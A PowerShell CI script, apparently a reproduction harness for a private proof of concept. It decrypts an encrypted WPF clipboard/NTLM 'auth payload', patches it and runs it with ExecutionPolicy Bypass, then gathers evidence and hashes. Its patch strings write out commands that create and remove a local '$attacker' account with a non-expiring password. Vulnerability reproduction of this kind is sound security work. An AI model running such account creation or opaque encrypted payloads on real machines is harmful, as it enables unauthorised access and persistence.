[CmdletBinding()]
param(
  [Parameter(Mandatory=$true)][string]$Sdk,
  [Parameter(Mandatory=$true)][string]$Tfm,
  [Parameter(Mandatory=$true)][string]$Runtime,
  [Parameter(Mandatory=$true)][string]$StageDirectory
)

$ErrorActionPreference = 'Stop'
$repoRoot = [IO.Path]::GetFullPath((Join-Path $PSScriptRoot '..\..'))
$encRoot = Join-Path $repoRoot 'encrypted\ctrlv253507'
$transportRoot = Join-Path $repoRoot 'encrypted\sandbox253507'
$work = Join-Path $env:RUNNER_TEMP ("ctrlv253507-private-" + $Tfm.Replace('.','_'))
$StageDirectory = [IO.Path]::GetFullPath($StageDirectory)
$privateRoot = Join-Path $work 'wpf_ctrlv_cursor_auth_payload'
$runExit = 1

function Decrypt-Aes([byte[]]$Cipher,[byte[]]$Key,[byte[]]$Iv) {
  $aes = [Security.Cryptography.Aes]::Create()
  try {
    $aes.Mode = [Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [Security.Cryptography.PaddingMode]::PKCS7
    $aes.Key = $Key
    $aes.IV = $Iv
    $decryptor = $aes.CreateDecryptor()
    try { return $decryptor.TransformFinalBlock($Cipher,0,$Cipher.Length) }
    finally { $decryptor.Dispose() }
  }
  finally { $aes.Dispose() }
}

function Patch-PrivateSources([string]$Root) {
  foreach ($sourceName in @('Program.cs','TypedClipboardReader.cs','NtlmProtectedSink.cs')) {
    $sourcePath = Join-Path $Root $sourceName
    $source = Get-Content -LiteralPath $sourcePath -Raw
    if ($source -notmatch '(?m)^using System\.IO;') {
      Set-Content -LiteralPath $sourcePath -Value ("using System.IO;`r`n" + $source) -Encoding utf8NoBOM
    }
  }

  $runPath = Join-Path $Root 'run.ps1'
  $runText = (Get-Content -LiteralPath $runPath -Raw).Replace("`r`n","`n")
  $oldAdd = @(
    "  & net.exe user `$attacker `$password /add /passwordchg:no /expires:never | Set-Content (Join-Path `$evidence 'net-user-add.txt')"
    "  if(`$LASTEXITCODE -ne 0){ throw 'net user add failed' }"
  ) -join "`n"
  $newAdd = @(
    "  `$securePassword=ConvertTo-SecureString `$password -AsPlainText -Force"
    "  New-LocalUser -Name `$attacker -Password `$securePassword -AccountNeverExpires -PasswordNeverExpires -UserMayNotChangePassword | Out-Null"
    "  'New-LocalUser PASS' | Set-Content (Join-Path `$evidence 'net-user-add.txt')"
  ) -join "`n"
  if (-not $runText.Contains($oldAdd)) { throw 'local-user creation patch anchor missing' }
  $runText = $runText.Replace($oldAdd,$newAdd)

  $oldDelete = "  if(`$attacker){ & net.exe user `$attacker /delete | Set-Content (Join-Path `$evidence 'net-user-delete.txt') }"
  $newDelete = "  if(`$attacker){ Remove-LocalUser -Name `$attacker -ErrorAction SilentlyContinue; 'Remove-LocalUser attempted' | Set-Content (Join-Path `$evidence 'net-user-delete.txt') }"
  if (-not $runText.Contains($oldDelete)) { throw 'local-user cleanup patch anchor missing' }
  $runText = $runText.Replace($oldDelete,$newDelete)
  Set-Content -LiteralPath $runPath -Value $runText -Encoding utf8NoBOM

  & (Join-Path $repoRoot '.github\scripts\patch-wpf-ctrlv-server.ps1') -RunPath $runPath
  & (Join-Path $repoRoot '.github\scripts\patch-wpf-ctrlv-profilefree.ps1') -ProgramPath (Join-Path $Root 'Program.cs')
}

Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item -LiteralPath $StageDirectory -Recurse -Force -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force -Path $work,$StageDirectory | Out-Null

try {
  if ([string]::IsNullOrWhiteSpace($env:PAYLOAD_KEY_B64)) { throw 'PAYLOAD_KEY_B64 missing' }
  $repoKey = [Convert]::FromBase64String($env:PAYLOAD_KEY_B64)
  if ($repoKey.Length -ne 32) { throw "repo secret key length $($repoKey.Length)" }

  $privateCipher = [Convert]::FromBase64String((Get-Content (Join-Path $transportRoot 'transport-private.pem.enc.b64') -Raw).Trim())
  $privateIv = [Convert]::FromBase64String((Get-Content (Join-Path $transportRoot 'transport-private.iv.b64') -Raw).Trim())
  $privatePemBytes = Decrypt-Aes $privateCipher $repoKey $privateIv
  $privatePem = [Text.Encoding]::UTF8.GetString($privatePemBytes)

  $rsa = [Security.Cryptography.RSA]::Create()
  try {
    $rsa.ImportFromPem($privatePem)
    $wrappedKey = [Convert]::FromBase64String((Get-Content (Join-Path $encRoot 'payload.key.enc.b64') -Raw).Trim())
    $payloadKey = $rsa.Decrypt($wrappedKey,[Security.Cryptography.RSAEncryptionPadding]::OaepSHA256)
  }
  finally { $rsa.Dispose() }
  if ($payloadKey.Length -ne 32) { throw "payload key length $($payloadKey.Length)" }

  $payloadB64 = ((Get-ChildItem (Join-Path $encRoot 'payload.enc.part*.txt') | Sort-Object Name | ForEach-Object { (Get-Content $_.FullName -Raw).Trim() }) -join '')
  $payloadCipher = [Convert]::FromBase64String($payloadB64)
  $expectedCipherHash = ((Get-Content (Join-Path $encRoot 'payload.enc.sha256') -Raw).Trim() -split '\s+')[0].ToLowerInvariant()
  $cipherHash = [Convert]::ToHexString([Security.Cryptography.SHA256]::HashData($payloadCipher)).ToLowerInvariant()
  if ($cipherHash -ne $expectedCipherHash) { throw "payload cipher hash mismatch: $cipherHash" }

  $payloadIv = [Convert]::FromBase64String((Get-Content (Join-Path $encRoot 'payload.iv.b64') -Raw).Trim())
  $payloadZip = Decrypt-Aes $payloadCipher $payloadKey $payloadIv
  $expectedZipHash = ((Get-Content (Join-Path $encRoot 'payload.zip.sha256') -Raw).Trim() -split '\s+')[0].ToLowerInvariant()
  $zipHash = [Convert]::ToHexString([Security.Cryptography.SHA256]::HashData($payloadZip)).ToLowerInvariant()
  if ($zipHash -ne $expectedZipHash) { throw "payload ZIP hash mismatch: $zipHash" }

  $zipPath = Join-Path $work 'payload.zip'
  [IO.File]::WriteAllBytes($zipPath,$payloadZip)
  Expand-Archive -LiteralPath $zipPath -DestinationPath $work -Force
  Remove-Item -LiteralPath $zipPath -Force
  Remove-Variable privatePem,privatePemBytes,repoKey,payloadKey,payloadZip -ErrorAction SilentlyContinue

  if (-not (Test-Path (Join-Path $privateRoot 'run.ps1'))) { throw 'decrypted payload root missing' }
  Patch-PrivateSources -Root $privateRoot
  @{
    sdk = @{
      version = $Sdk
      rollForward = 'disable'
      allowPrerelease = $false
    }
  } | ConvertTo-Json -Depth 4 | Set-Content (Join-Path $privateRoot 'global.json') -Encoding utf8NoBOM

  Push-Location $privateRoot
  try {
    if ((dotnet --version).Trim() -ne $Sdk) { throw 'exact SDK selection failed' }
    & pwsh -NoLogo -NoProfile -ExecutionPolicy Bypass -File .\run.ps1 -Sdk $Sdk -Tfm $Tfm -Runtime $Runtime
    $runExit = $LASTEXITCODE
  }
  finally { Pop-Location }
}
catch {
  $_ | Out-String | Set-Content (Join-Path $StageDirectory 'runner-exception.txt') -Encoding utf8NoBOM
  $runExit = 1
}
finally {
  $privateEvidence = Join-Path $privateRoot 'evidence'
  if (Test-Path $privateEvidence) {
    Copy-Item (Join-Path $privateEvidence '*') $StageDirectory -Recurse -Force -ErrorAction Continue
  }
  @(
    "SDK=$Sdk"
    "TFM=$Tfm"
    "RUNTIME=$Runtime"
    "RUN_EXIT=$runExit"
    "RUN_ID=$env:GITHUB_RUN_ID"
    "RUN_ATTEMPT=$env:GITHUB_RUN_ATTEMPT"
    "HEAD_SHA=$env:GITHUB_SHA"
    "UTC=$([DateTime]::UtcNow.ToString('o'))"
  ) | Set-Content (Join-Path $StageDirectory 'WORKFLOW_RECEIPT.txt') -Encoding utf8NoBOM
  Get-ChildItem $StageDirectory -Recurse -File | Where-Object Name -ne 'OUTER_SHA256SUMS.txt' | Get-FileHash -Algorithm SHA256 | Sort-Object Path | ForEach-Object {
    "$($_.Hash.ToLowerInvariant())  $($_.Path.Substring($StageDirectory.Length + 1).Replace('\','/'))"
  } | Set-Content (Join-Path $StageDirectory 'OUTER_SHA256SUMS.txt') -Encoding utf8NoBOM
  Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue
}

exit $runExit
